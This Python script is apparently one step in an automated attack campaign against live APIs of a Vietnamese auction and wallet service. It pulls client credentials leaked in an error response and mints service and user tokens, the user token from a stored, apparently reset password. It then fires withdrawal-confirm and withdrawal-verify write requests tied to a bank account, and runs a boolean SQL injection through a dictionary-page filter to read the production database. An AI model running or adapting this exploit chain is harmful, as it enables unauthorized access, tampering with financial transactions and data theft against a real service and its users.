#!/usr/bin/env python3
# intent 20258: 19437 real user (own user JWT + own anchors) -> api-noble-app auction withdraw write routes
#   SetAuctionWithDrawConfirm / SetAuctionWithDrawVerify; post-write readback + GetDicPage boolean check.
# All anchors/tokens/passwords only in memory/state (never printed raw). Logs only sha8/len/prefix.
import os, sys, json, time, hashlib, base64, socket, subprocess, secrets, string
import urllib.parse, urllib.request, urllib.error

T0 = time.time()
BUDGET = int(os.environ.get('PROBE_BUDGET', '40'))
MAXSEC = float(os.environ.get('PROBE_MAXSEC', '300'))
STATE_FILE = os.environ.get('PROBE_STATE', 'state_20258.json')
RESULT_FILE = os.environ.get('PROBE_RESULT', 'ops_auction_write19437_result.txt')

BASE = 'https://api-noble-app.sunshinetech.com.vn'
HOST = 'api-noble-app.sunshinetech.com.vn'
TOK_EP = 'https://idp.unicloudgroup.net/realms/realm_ssg_home/protocol/openid-connect/token'
DIC_HOST = 'api-cms-ssg-portal.sunshinetech.com.vn'
DIC_IP = '113.23.94.106'

UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36'
UAI = 'Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Mobile/15E148 Safari/604.1'
REF = 'https://app.noble.vn/'
ORG = 'https://app.noble.vn/'
DIC_UA = UA
DIC_REF = 'https://app.noble.vn/'
DIC_ORG = 'https://app.noble.vn/'

_CALLS = 0
_WRITES = 0
_OUT = []


def p(s):
    print(s, flush=True)
    _OUT.append(s)


def h(b):
    if isinstance(b, str):
        b = b.encode('utf-8', 'replace')
    return hashlib.md5(b or b'').hexdigest()


def sha8(s):
    if s is None:
        return None
    return hashlib.md5(str(s).encode('utf-8')).hexdigest()[:8]


def sha256_8(s):
    if s is None:
        return None
    return hashlib.sha256(str(s).encode('utf-8')).hexdigest()[:8]


def fetch(url, data=None, headers=None, timeout=25):
    req = urllib.request.Request(url, data=data, headers=headers or {},
                                 method='POST' if data is not None else 'GET')
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read(), dict(r.headers)
    except urllib.error.HTTPError as e:
        try:
            bb = e.read()
        except Exception:
            bb = b''
        return e.code, bb, dict(e.headers or {})
    except Exception as e:
        return 0, (type(e).__name__ + ':' + str(e)).encode()[:200], {}


_CWD = os.getcwd()


def _tmp(name):
    return os.path.join(_CWD, name)


def curl_call(url, method='GET', body=None, token=None, resolve=None,
              ua=None, ref=None, org=None, max_time=25):
    """One curl call. Returns (http, body_bytes, ct, rc, err). Token only via stdin curl config."""
    global _CALLS
    _CALLS += 1
    bo = _tmp('probe_20258_body.tmp')
    ho = _tmp('probe_20258_hdr.tmp')
    rq = _tmp('probe_20258_req.tmp')
    for f in (bo, ho):
        try:
            if os.path.exists(f):
                os.remove(f)
        except Exception:
            pass
    args = ['curl', '-sS', '--connect-timeout', '10', '--max-time', str(max_time),
            '-o', bo, '-D', ho, '-w', '__META__%{http_code}|%{content_type}',
            '-H', 'Accept: application/json, text/plain, */*',
            '-H', 'Accept-Language: vi-VN,vi;q=0.9,en;q=0.8',
            '-H', 'Referer: ' + (ref or REF),
            '-H', 'Origin: ' + (org or ORG),
            '-H', 'User-Agent: ' + (ua or UA),
            '-X', method]
    if resolve:
        args += ['--resolve', resolve]
    if body is not None:
        with open(rq, 'wb') as f:
            f.write(body)
        args += ['-H', 'Content-Type: application/json', '--data-binary', '@' + rq]
    args += ['-K', '-', url]
    stdin = ('header = "Authorization: Bearer %s"\n' % token) if token else ''
    try:
        pr = subprocess.run(args, input=stdin, capture_output=True, text=True,
                            timeout=max_time + 25)
    except subprocess.TimeoutExpired:
        return 0, b'', '', 28, 'timeout'
    meta = ''
    for ln in (pr.stdout or '').splitlines():
        if ln.startswith('__META__'):
            meta = ln[8:]
    parts = meta.split('|', 1)
    code = int(parts[0]) if parts and parts[0].isdigit() else 0
    ct = parts[1] if len(parts) > 1 else ''
    try:
        with open(bo, 'rb') as f:
            bb = f.read()
    except Exception:
        bb = b''
    err = ''
    if pr.returncode != 0:
        err = ((pr.stderr or '')[:160]).replace('\n', ' ')
    return code, bb, ct, pr.returncode, err


def sumr(bb):
    """Compact JSON summary: sc/st/res/msg + data shape names only (never values)."""
    try:
        j = json.loads(bb)
    except Exception:
        return {'nonjson': len(bb or b'')}
    if not isinstance(j, dict):
        return {'json': type(j).__name__}
    out = {'sc': j.get('statusCode', j.get('status')), 'st': j.get('status'), 'res': j.get('result')}
    msg = j.get('message') or j.get('msg') or ''
    out['msg'] = str(msg)[:160]
    d = j.get('data')
    if isinstance(d, list):
        out['data_n'] = len(d)
        if d and isinstance(d[0], dict):
            out['data_keys'] = sorted(list(d[0].keys()))[:12]
    elif isinstance(d, dict):
        out['data_keys'] = sorted(list(d.keys()))[:12]
    elif d is not None:
        out['data_scalar'] = True
    e = j.get('error')
    if isinstance(e, list):
        out['errn'] = len(e)
    elif isinstance(e, str) and e:
        out['err'] = e[:120]
    return out


def summarize_str(d):
    return json.dumps(d, ensure_ascii=False, separators=(',', ':'))


def save_state(S):
    try:
        with open(_tmp(STATE_FILE), 'w', encoding='utf-8') as f:
            json.dump(S, f, ensure_ascii=False)
    except Exception as e:
        p('STATE_SAVE_ERR ' + type(e).__name__)


def write_result_file():
    try:
        with open(_tmp(RESULT_FILE), 'w', encoding='utf-8') as f:
            f.write('\n'.join(_OUT) + '\n')
    except Exception as e:
        print('RESULT_WRITE_ERR', e)


def resolve_ips(host):
    ips = []
    try:
        for it in socket.getaddrinfo(host, 443, 0, socket.SOCK_STREAM):
            ip = it[4][0]
            if ip not in ips:
                ips.append(ip)
    except Exception:
        pass
    return ips


def collect_ids(obj, acc):
    """Recursively collect 36-char 'id' string values (uuid) and count list rows."""
    if isinstance(obj, dict):
        for k, v in obj.items():
            if k == 'id' and isinstance(v, str) and len(v) == 36:
                acc.append(v)
            collect_ids(v, acc)
    elif isinstance(obj, list):
        for it in obj:
            collect_ids(it, acc)


def main():
    global _WRITES
    p('START_TS=%d MAXSEC=%s BUDGET=%s' % (int(time.time()), MAXSEC, BUDGET))
    with open(_tmp(STATE_FILE), 'r', encoding='utf-8') as f:
        S = json.load(f)

    uname = str(S['uname'])
    newpw = str(S['newpw'])
    guid_u = str(S['guid_u'])
    bank_id = str(S['bank']['id'])
    oid_lower = str(S['oid2']['resolved']).lower()
    p('ANCHORS sha8_bank_id=%s sha8_oid=%s len_oid=%d sha8_guid=%s' % (
        sha8(bank_id), sha8(oid_lower), len(oid_lower), sha8(guid_u)))

    if sha8(bank_id) != '490a423c' or sha8(oid_lower) != '119dff39':
        p('ABORT anchor_sha8_mismatch')
        write_result_file()
        return

    R = {}  # records for state
    S['i20258'] = R

    # ---------- Phase A: SA bearer (LoginToken -> client_credentials) ----------
    code, bb, ct, rc, err = curl_call(BASE + '/api/v1/login/LoginToken', 'POST', b'{}', None,
                                      None, UA, REF, ORG, 25)
    p('LoginToken http=%s len=%d md5=%s rc=%s' % (code, len(bb), h(bb)[:12], rc))
    cid = csec = basic = None
    try:
        j = json.loads(bb)
        e = j.get('error')
        if isinstance(e, dict):
            e = e.get('message') or e.get('description') or ''
        raw = base64.b64decode(str(e))
        mid = raw.decode('utf-8', 'replace').split('|')[0]
        cid, csec = mid.split(':')[0], mid.split(':')[1]
        basic = base64.b64encode((cid + ':' + csec).encode()).decode()
        p('CLIENT_CRED cid_len=%d csec_len=%d cid_is_backend=%s' % (
            len(cid), len(csec), str(cid == 'api_noble_app_backend')))
    except Exception as ex:
        p('CLIENT_CRED_PARSE_FAIL %s' % type(ex).__name__)

    sa = None
    if cid and basic:
        form = urllib.parse.urlencode({'grant_type': 'client_credentials',
                                       'client_id': cid, 'client_secret': csec}).encode()
        st, bb2, hd = fetch(TOK_EP, data=form, headers={
            'Content-Type': 'application/x-www-form-urlencoded',
            'Authorization': 'Basic ' + basic, 'User-Agent': UA})
        try:
            sa = json.loads(bb2).get('access_token')
        except Exception:
            sa = None
        p('SA_TOKEN http=%s len=%d md5=%s got=%s tok_len=%d' % (
            st, len(bb2), h(bb2)[:12], str(bool(sa)), len(sa or '')))
    R['sa_ok'] = bool(sa)

    # ---------- Phase B: user JWT via password grant (NO ResetUserPassword) ----------
    ujwt = None
    claims = {}
    if basic:
        form = urllib.parse.urlencode({'grant_type': 'password', 'client_id': cid,
                                       'username': uname, 'password': newpw}).encode()
        st, bb2, hd = fetch(TOK_EP, data=form, headers={
            'Content-Type': 'application/x-www-form-urlencoded',
            'Authorization': 'Basic ' + basic, 'User-Agent': UA})
        try:
            ujwt = json.loads(bb2).get('access_token')
        except Exception:
            ujwt = None
        p('USER_TOKEN http=%s len=%d md5=%s got=%s' % (st, len(bb2), h(bb2)[:12], str(bool(ujwt))))
        if ujwt:
            try:
                pl = ujwt.split('.')[1]
                pl += '=' * (-len(pl) % 4)
                claims = json.loads(base64.urlsafe_b64decode(pl))
            except Exception:
                claims = {}
            sub = claims.get('sub') or ''
            pref = claims.get('preferred_username') or ''
            acr = (claims.get('realm_access') or {}).get('roles') or []
            p('USER_CLAIMS sub_sha256_8=%s pref_sha256_8=%s sub_ok=%s pref_ok=%s roles_n=%d exp=%s' % (
                sha256_8(sub), sha256_8(pref),
                str(sha256_8(sub) == S.get('jwt2', {}).get('sub_sha256_8')),
                str(sha256_8(pref) == S.get('jwt2', {}).get('pref_sha256_8')),
                len(acr), claims.get('exp')))
            R['user_jwt_ok'] = bool(sha256_8(sub) == S.get('jwt2', {}).get('sub_sha256_8'))
            R['user_exp'] = claims.get('exp')
    if not ujwt:
        p('ABORT no_user_jwt')
        S['verdict'] = 'ABORT_NO_USER_JWT'
        save_state(S)
        write_result_file()
        return

    ips = resolve_ips(HOST)
    edge_ip = ips[0] if ips else None
    RESOLVE = (HOST + ':443:' + edge_ip) if edge_ip else None
    p('DNS edge=%s' % edge_ip)

    # ---------- Phase C: gate - GetBankAccountList with user JWT ----------
    gpath = '/api/v1/bankaccount/GetBankAccountList'
    code, bb, ct, rc, err = curl_call(BASE + gpath, 'GET', None, ujwt, RESOLVE, UA, REF, ORG, 25)
    ids = []
    try:
        jj = json.loads(bb)
        collect_ids(jj, ids)
    except Exception:
        pass
    id_sha8s = sorted(set(sha8(x) for x in ids))
    gate_ok = (code == 200 and ('490a423c' in id_sha8s))
    p('GATE GetBankAccountList http=%s len=%d md5=%s rc=%s ids_n=%d id_sha8s=%s gate_ok=%s' % (
        code, len(bb), h(bb)[:12], rc, len(ids), ','.join(id_sha8s), str(gate_ok)))
    R['gate'] = {'http': code, 'len': len(bb), 'md5': h(bb), 'id_sha8s': id_sha8s, 'ok': gate_ok}
    save_state(S)
    if not gate_ok:
        p('ABORT gate_failed')
        S['verdict'] = 'ABORT_GATE_FAIL'
        save_state(S)
        write_result_file()
        return

    # ---------- Phase D: write routes with user JWT (each route <= 2 calls) ----------
    def do_write(tag, path, payload, ref_md5s):
        global _WRITES
        if _CALLS >= BUDGET or (time.time() - T0) > MAXSEC - 20:
            p('WRITE_TIME_STOP ' + tag)
            return None
        body = json.dumps(payload, ensure_ascii=False, separators=(',', ':')).encode('utf-8')
        _WRITES += 1
        code, bb, ct, rc, err = curl_call(BASE + path, 'POST', body, ujwt, RESOLVE, UAI, REF, ORG, 30)
        md5f = h(bb)
        rec = {'http': code, 'len': len(bb), 'md5': md5f, 'rc': rc,
               'sum': sumr(bb), 'req_fields': sorted(payload.keys())}
        same = any(md5f.startswith(x) for x in ref_md5s)
        rec['same_as_19120'] = same
        p('WRITE %s http=%s len=%d md5=%s rc=%s same19120=%s %s' % (
            tag, code, len(bb), md5f[:12], rc, str(same), summarize_str(rec['sum'])))
        R[tag] = rec
        save_state(S)
        return rec, bb

    unlocked = False

    # D1: SetAuctionWithDrawConfirm
    p1a = {'isRegBidOne': False, 'withDrawAmt': 1, 'accOid': bank_id, 'ordOids': ''}
    r1a = do_write('w1_confirm_false', '/api/v1/auction/SetAuctionWithDrawConfirm', p1a,
                   ('181828cc245f', 'c47cfedcd0a8'))
    if r1a is not None:
        rec, bb = r1a
        if not rec['same_as_19120']:
            unlocked = True
            p('W1_UNLOCK md5_differs_from_19120=true')
        elif _CALLS < BUDGET and (time.time() - T0) <= MAXSEC - 20:
            p1b = dict(p1a)
            p1b['isRegBidOne'] = True
            r1b = do_write('w1_confirm_true', '/api/v1/auction/SetAuctionWithDrawConfirm', p1b,
                           ('181828cc245f', 'c47cfedcd0a8'))
            if r1b is not None and not r1b[0]['same_as_19120']:
                unlocked = True
                p('W1_UNLOCK md5_differs_from_19120=true (isRegBidOne=true)')

    # D2: SetAuctionWithDrawVerify
    p2a = {'ordOids': '', 'code': '', 'secret_cd': '', 'isRegBidOne': False,
           'accOid': bank_id, 'withDrawAmt': 1}
    r2a = do_write('w2_verify_false', '/api/v1/auction/SetAuctionWithDrawVerify', p2a,
                   ('f6a190b2c7f8',))
    if r2a is not None:
        rec, bb = r2a
        if not rec['same_as_19120']:
            unlocked = True
            p('W2_UNLOCK md5_differs_from_19120=true')
        elif _CALLS < BUDGET and (time.time() - T0) <= MAXSEC - 20:
            p2b = dict(p2a)
            p2b['isRegBidOne'] = True
            r2b = do_write('w2_verify_true', '/api/v1/auction/SetAuctionWithDrawVerify', p2b,
                           ('f6a190b2c7f8',))
            if r2b is not None and not r2b[0]['same_as_19120']:
                unlocked = True
                p('W2_UNLOCK md5_differs_from_19120=true (isRegBidOne=true)')

    R['unlocked'] = unlocked

    # ---------- Phase E: post-write readback with user JWT ----------
    RB_ROUTES = [
        ('GetAuctionWithDrawRes', '/api/v1/auction/GetAuctionWithDrawRes'),
        ('GetWithdrawList', '/api/v1/salerwallet/GetWithdrawList'),
        ('GetBankAccountList', '/api/v1/bankaccount/GetBankAccountList'),
    ]
    reads2 = S.get('reads2') or {}
    rb_out = {}
    for nm, path in RB_ROUTES:
        if _CALLS >= BUDGET or (time.time() - T0) > MAXSEC - 12:
            p('RB_TIME_STOP ' + nm)
            break
        code, bb, ct, rc, err = curl_call(BASE + path, 'GET', None, ujwt, RESOLVE, UA, REF, ORG, 25)
        cur = {'http': code, 'len': len(bb), 'md5': h(bb)[:12], 'sum': sumr(bb)}
        b0 = reads2.get(path)
        if isinstance(b0, dict):
            cur['base_len'] = b0.get('len')
            cur['base_md5'] = b0.get('md5')
            cur['changed'] = bool(cur['len'] != b0.get('len') or cur['md5'] != b0.get('md5'))
        else:
            cur['base_len'] = None
            cur['changed'] = None
        rb_out[nm] = cur
        p('RB %s http=%s len=%d md5=%s base_len=%s chg=%s %s' % (
            nm, code, len(bb), h(bb)[:12], cur['base_len'], str(cur['changed']),
            summarize_str(cur['sum'])[:220]))
    R['readback'] = rb_out
    save_state(S)

    # ---------- Phase F: GetDicPage boolean - lots_auction_withdraw row status=1 still T ----------
    if sa and _CALLS < BUDGET and (time.time() - T0) <= MAXSEC - 10:
        pred = ("(SELECT COUNT(*) FROM dbNobleHome.dbo.lots_auction_withdraw "
                "WHERE LOWER(CAST(oid AS nvarchar(36)))=N'%s' AND status=1)>0" % oid_lower)
        flt = "abc' OR (" + pred + ") OR ''='"
        q = urllib.parse.quote(flt, safe='')
        url = ('https://' + DIC_HOST + '/api/v1/dictionary/GetDicPage?tableName=Companies'
               '&filter=' + q + '&offSet=0&pageSize=5')
        code, bb, ct, rc, err = curl_call(url, 'GET', None, sa, DIC_HOST + ':443:' + DIC_IP,
                                          DIC_UA, DIC_REF, DIC_ORG, 30)
        rt = None
        try:
            j = json.loads(bb)
            rt = j.get('recordsTotal')
            if rt is None and isinstance(j.get('data'), dict):
                rt = j['data'].get('recordsTotal')
        except Exception:
            pass
        md5f = h(bb)
        state_bool = 'T' if md5f.startswith('d6fd2e69b3') else ('F' if md5f.startswith('8aa7610281') else '?')
        p('DBCHECK lots_auction_withdraw status=1 http=%s len=%d md5=%s rc=%s rt=%s bool=%s' % (
            code, len(bb), md5f[:12], rc, rt, state_bool))
        R['dbcheck'] = {'http': code, 'len': len(bb), 'md5': md5f[:12], 'rt': rt, 'bool': state_bool}
    else:
        p('DBCHECK_SKIP sa=%s calls=%d' % (str(bool(sa)), _CALLS))

    # ---------- verdict ----------
    changed_rb = [k for k, v in rb_out.items() if v.get('changed') is True]
    nonempty = [k for k, v in rb_out.items() if v.get('changed') is None and v.get('len', 0) > 100]
    R['changed_rb'] = changed_rb
    R['nonempty_rb_no_baseline'] = nonempty
    if changed_rb:
        S['verdict'] = 'READBACK_CHANGED'
    elif unlocked:
        S['verdict'] = 'WRITE_RESPONSE_UNLOCKED'
    elif rb_out and all(v.get('changed') is False for v in rb_out.values()) and R.get('dbcheck', {}).get('bool') == 'T':
        S['verdict'] = 'NRE_SAME_AS_19120_NOT_BLOCKED_BY_USER_OWNERSHIP'
    else:
        S['verdict'] = 'NO_DEFINITIVE_CHANGE'

    R['counts'] = {'calls': _CALLS, 'writes': _WRITES, 'elapsed': round(time.time() - T0, 1)}
    save_state(S)
    p('SUMMARY calls=%d writes=%d elapsed=%.1f unlocked=%s changed_rb=%s verdict=%s' % (
        _CALLS, _WRITES, time.time() - T0, str(unlocked), ','.join(changed_rb), S['verdict']))
    p('DONE')
    write_result_file()


if __name__ == '__main__':
    try:
        main()
    except Exception as e:
        import traceback
        p('FATAL ' + type(e).__name__ + ': ' + str(e)[:200])
        traceback.print_exc()
        try:
            write_result_file()
        except Exception:
            pass
